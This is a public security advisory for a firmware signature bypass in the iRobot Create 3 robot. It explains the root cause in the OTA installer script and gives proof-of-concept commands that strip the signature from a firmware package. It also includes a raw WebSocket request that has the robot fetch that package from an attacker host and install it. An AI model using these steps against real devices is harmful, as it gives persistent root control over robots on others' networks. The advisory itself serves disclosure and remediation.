# [CVE-TBD] iRobot Create 3 H.1.1 Firmware Signature Verification Bypass (CWE-347)

## VulDB Submission Fields

- Vendor: iRobot
- Product: Create 3
- Version or Commit: H.1.1 (also affects I.0.0.FastDDS)
- Vulnerability: Firmware Signature Verification Bypass (CWE-347)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/irobot-create3/01-firmware-update-signature-bypass
- Description:

```
A firmware signature verification bypass vulnerability was discovered in the iRobot Create 3 educational robot firmware H.1.1 (product version H.1.1+daredevil-create3-releases+37, OS linux+create3_H.1.1+daredevil-create3-releases+37) and is still present in the latest available release I.0.0.FastDDS. The OTA installer /usr/bin/ota_install.sh (sha256 310be11a6755d1a89ed4e48293d1f770022ddad16e41b21fb7c1040dc458d2df, byte-identical in both releases) defaults to DEVMODE_PARAMS="--signature-check-optional --hash-optional" and only switches to mandatory verification when the running build reports PRODUCTION or when the incoming update package itself contains sw-description.sig. Both shipped images report "Build Type: development", and the second condition is derived from the package under verification, so an attacker simply removes sw-description.sig from a .swu file and SWUpdate installs it without any cryptographic proof of origin. The update package is fetched from a URL chosen by the client: the unauthenticated web interface exposes the WebSocket endpoint /firmware-update-ws (subprotocol "dynamic") which runs /opt/irobot/bin/get-firmware-update.sh with the attacker-supplied URL (wget -O /data/latest_ota.swu) and then runs /usr/bin/ota_install.sh -f /data/latest_ota.swu. Reproduction: with the vendor image Create3-H.1.1.swu, deleting the single cpio entry sw-description.sig and repacking leaves a package that SWUpdate accepts under the flags selected by ota_install.sh (swupdate -i unsigned.swu -k <device key> --signature-check-optional --hash-optional -c prints "successfully checked"), while the same package is rejected without those flags ("Failed to extract meta information") and a signed package with a wrong key is rejected with "EVP_DigestVerifyFinal failed". The attacker therefore replaces the kernel (fitImage) and the complete root filesystem (base-image-sundial.squashfs-xz) and obtains persistent code execution as root. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The iRobot Create 3 is a ROS 2 educational robot based on Yocto Linux (MIPS32r2, musl). Firmware
updates are SWUpdate `.swu` packages (a cpio archive whose first entry is `sw-description`, followed
by `sw-description.sig`, `swupdate-install.sh`, `fitImage` and `base-image-sundial.squashfs-xz`).
The vendor signs the release images, and the device carries RSA public keys extracted from the
`crypto` MTD partition, so the design intends the updates to be authenticated.

The installer script that decides *whether* to authenticate them is `/usr/bin/ota_install.sh`.
It selects the verification policy from two inputs: whether the running build is a production
build, and whether the *incoming package* contains a signature file. Because the shipped builds
are development builds, and because an attacker controls the package, both conditions can be made
to fall through, leaving SWUpdate with `--signature-check-optional --hash-optional` — the documented
"install image even if signature check fails" mode. An unsigned or attacker-signed image is then
flashed.

### Affected Product

- Vendor: iRobot (iRobot Education)
- Product: Create 3 Educational Robot (codename "Daredevil", board `sundial`, hardware revision 1.1)
- Firmware:
  - **H.1.1** — `Create3-H.1.1.swu`, SHA-256 `736a637e09d2331d9cba76c284ba30dc0c26d29054d668a78e76d64c853469e0`,
    OS `linux+create3_H.1.1+daredevil-create3-releases+37`, build timestamp 20230321021037
  - **I.0.0.FastDDS** — `Create3-I.0.0.FastDDS.swu`, SHA-256 `f51f346cced642790154a7f81c35284e787adda34d4af0201cc0b33b332cd150`,
    OS `linux+create3_I.0.0+daredevil-create3-releases+58`, build timestamp 20240823215204
- Vulnerable component: `/usr/bin/ota_install.sh` (shell; SHA-256 `310be11a6755d1a89ed4e48293d1f770022ddad16e41b21fb7c1040dc458d2df`,
  identical in both images) and `/usr/bin/swupdate` (SWUpdate v2018.11.0)
- Web entry point: `/usr/bin/create3-webserver` 0.2.0 (Rust; tiny_http 0.8.2 / rouille 3.5.0 /
  handlebars 4.2.1), started as root from `/opt/irobot/www`

### Vulnerability Details and Root Cause

`/usr/bin/ota_install.sh`:

```sh
# == SHOULD WE ENFORCE SIGNATURE CHECKING ON UPGRADE? ==
# Let's start by saying: NO
DEVMODE_PARAMS="--signature-check-optional --hash-optional"
...
# If we're running production code, then YES
if version | grep -q PRODUCTION; then
    DEVMODE_PARAMS=""
fi
# If the code was signed, then YES
if cpio -it --quiet -F $OTA_FILE | grep -q sw-description.sig; then
    DEVMODE_PARAMS=""
fi
...
for f in /tmp/mtal-keys/*; do
    KEYFILE=$f
    (if swupdate -i $OTA_FILE -k $KEYFILE $DEVMODE_PARAMS -b "$MTD_BLACKLIST" ...
```

Three defects combine into a bypass:

1. **Insecure default.** Verification is optional unless explicitly armed; the source comment
   states the choice ("Let's start by saying: NO").
2. **The arming condition depends on the running build, and both shipped builds are development
   builds.** `/usr/bin/version` prints `Build Type: development` on H.1.1 and on I.0.0, so
   `version | grep -q PRODUCTION` never matches on the analysed images and the strict mode is
   never selected.
3. **The other arming condition trusts the package being installed.** `cpio -it ... | grep -q
   sw-description.sig` is evaluated against the attacker-supplied `.swu`. Removing
   `sw-description.sig` from a package therefore *downgrades* the verification mode rather than
   causing the package to be rejected.

SWUpdate documents the resulting behaviour in its own help output:

```
--signature-check-optional : Install image even if signature check fails
--hash-optional            : Install image even if sha256 hash values are missing
```

The `sha256sum` values in `sw-description` are attacker-controlled as well (they are part of the
package), so `--hash-optional`/self-consistent hashes provide no authenticity either.

### Vulnerable Component / Function / Call Chain

```
create3-webserver (root)
  → WebSocket /firmware-update-ws (subprotocol "dynamic"), message = client-supplied URL
  → /opt/irobot/bin/get-firmware-update.sh <url>
        /usr/bin/wget "$URL" -O /data/latest_ota.swu
  → /usr/bin/ota_install.sh -f /data/latest_ota.swu
        cpio -it --quiet -F /data/latest_ota.swu | grep -q sw-description.sig   # absent
        DEVMODE_PARAMS stays "--signature-check-optional --hash-optional"
        swupdate -i /data/latest_ota.swu -k <MTAL key> --signature-check-optional --hash-optional
        → unsigned kernel + rootfs written, device reboots into attacker firmware
```

`/opt/irobot/bin/get-firmware-update.sh` (SHA-256 `a9fbbe2ad9b26f7c832521aeac932b2e3d6c6a5152b8a807ece85737e6a3f68a`,
identical in both releases) performs no validation of its own beyond passing the URL to `wget`:

```sh
if [ -z "$1" ]; then
    URL=https://edu.irobot.com/create3-latest-fw
else
    URL="$1"
fi
FILE=/data/latest_ota.swu
/usr/bin/wget "$URL" -O "$FILE"
```

### Authentication Requirements and Attack Conditions

- The web interface has **no authentication** of any kind: there is no login route, no session
  cookie, no token and no password in the template set
  (`home`, `wifi`, `firmware-update`, `logs`, `ros-config`, `serial-config`, `beta-datetime`,
  `wpa-supp-override`, `about`).
- The factory firewall `/etc/iptables/production.rules` (selected by default by
  `/etc/init.d/firewall.init` when `SYSTEM_ACCESS` is unset) sets `-P INPUT DROP` but explicitly
  accepts `-A INPUT -p tcp -m tcp --dport 80 -j ACCEPT` from **any** interface, so the web server
  is reachable from the Wi-Fi network the robot is joined to.
- The robot's provisioning access point is an **open** network: `/etc/hostapd.conf` contains
  `interface=p2p0`, `ssid=Roomba-1234567890123456`, `auth_algs=3` and no `wpa=`, `wpa_key_mgmt=`
  or `wpa_passphrase` directive, i.e. WPA is disabled. An attacker within radio range during
  provisioning can join and reach `192.168.10.1:80`.
- No credentials, keys or user interaction are required.

### Proof of Concept and Reproduction

`poc.py` performs the whole client side: it serves the crafted package over HTTP and drives the
WebSocket. The essential steps are:

1. Build the package from the vendor image, removing only the signature entry:

   ```sh
   mkdir pkg && cd pkg
   cpio -idm < Create3-H.1.1.swu
   rm sw-description.sig
   printf "sw-description\nswupdate-install.sh\nfitImage\nbase-image-sundial.squashfs-xz\n" \
       | cpio -o -H crc > ../unsigned.swu
   cpio -it < ../unsigned.swu           # no sw-description.sig
   ```

2. Serve it and command the robot to install it (`poc.py`, or any WebSocket client):

   ```
   GET /firmware-update-ws HTTP/1.1
   Host: <robot>
   Upgrade: websocket
   Connection: Upgrade
   Sec-WebSocket-Key: <base64 16 bytes>
   Sec-WebSocket-Version: 13
   Sec-WebSocket-Protocol: dynamic

   <text frame> http://<attacker>:8000/unsigned.swu
   ```

3. The robot answers on the same socket:

   ```
   {"status":"Halting Create application"}
   {"status":"Downloading firmware from: http://<attacker>:8000/unsigned.swu"}
   {"status":"Successfully downloaded http://<attacker>:8000/unsigned.swu"}
   {"countdown":true}
   ```

   and the install log `/opt/irobot/logs/firmware_install/OTA_UPDATE.log` records
   `Script /usr/bin/ota_install.sh called with parameters -f /data/latest_ota.swu`.

`poc-request.txt` contains the raw handshake and frames.

### Observed Results and Evidence

The signature decision was measured on the real `/usr/bin/swupdate` binary extracted from the
firmware, in `--check` mode (`-c`, verification only, nothing written), with a throwaway RSA public
key standing in for the device MTAL key:

| # | Package | Flags | Result |
|---|---|---|---|
| A | vendor H.1.1 with `sw-description.sig` removed | `--signature-check-optional --hash-optional` | **PASS** — `successfully checked '/poc/unsigned.swu'` |
| B | same unsigned package | strict (no optional flags) | FAIL — `Failed to extract meta information` |
| C | original signed package | strict | FAIL — `EVP_DigestVerifyFinal failed` (wrong key) |
| D | original signed package | optional flags | PASS — `successfully checked` |

Test A is exactly the flag set selected by `ota_install.sh` for this package; a `sh -x` trace of the
unmodified script on the unsigned package confirms the selection:

```
+ DEVMODE_PARAMS='--signature-check-optional --hash-optional'
+ swupdate -i /poc/unsigned.swu -k '/tmp/mtal-keys/*' --signature-check-optional --hash-optional ...
```

End-to-end on the emulated device (real MIPS web server and real shell scripts), an untrusted client
address triggered the complete chain and produced
`{"error":"command [\"/usr/bin/ota_install.sh\", \"-f\", \"/data/latest_ota.swu\"] exited with code 66"}`
only because the emulated download child cannot complete under user-mode emulation; the
`execve` of `get-firmware-update.sh` with the attacker URL and the `OTA_UPDATE.log` entry prove that
both stages ran. The identical chain was reproduced on I.0.0.FastDDS.

### Security Impact

- Replacement of the kernel and the entire root filesystem with attacker-controlled content.
- Persistent code execution as root on the robot; survives reboots and factory reset of user data.
- Because the robot is a mobile platform with motors and cliff sensors, and because the installed
  firmware also carries the ROS 2 application and safety parameters, the impact extends to physical
  behaviour of the device and to every network the robot subsequently joins.
- No credentials or user interaction are required; the attacker only needs to reach TCP/80.

### CWE and CVSS

- CWE-347: Improper Verification of Cryptographic Signature
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8) — adjacent network (the robot's Wi-Fi LAN or
  its open provisioning AP), no privileges, no user interaction, high confidentiality, integrity
  and availability impact.

### Related CVEs / Novelty Analysis

- No CVE, vendor advisory or public report describing a firmware signature verification defect in
  the iRobot Create 3 was found. NVD keyword searches for "iRobot", "Create 3" and "sundial" return
  no matching entry; the `iRobotEducation/create3_docs` repository publishes release notes and
  firmware downloads but no security advisories.
- Public work on other iRobot platforms (for example the Roomba reverse-engineering projects) does
  not cover this Yocto/SWUpdate design or this installer script.
- The defect is independent of the previously known general class of "unsigned OTA" issues in other
  vendors: it is a specific policy-selection bug in this installer, reachable through this web
  server, and it is still present in the newest available release.
- It is distinct from the missing-authentication issue described in
  `02-webserver-missing-authentication`: even a fully
  authenticated, legitimate update path would still install an unsigned image, and removing the
  optional-signature default fixes this defect on its own.

### Suggested Remediation

- Remove the `--signature-check-optional --hash-optional` default. Signature verification must be
  mandatory for every package except on an explicitly authorised, physically gated recovery path.
- Never derive the verification policy from the package being verified (`sw-description.sig`
  presence); a package without a signature must be rejected, not downgraded.
- Verify the downloaded file's signature in the web server (or in a dedicated downloader) before it
  is handed to `ota_install.sh`, and install only from a root-owned path.
- Pin the expected signer: accept only the keys provisioned in the MTAL partition and reject any
  package whose signer is unknown, including in development builds.
- Enable `--no-downgrading` so that an attacker cannot reinstall an older, vulnerable release.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested
(`CVE-TBD`). This directory is the public advisory.
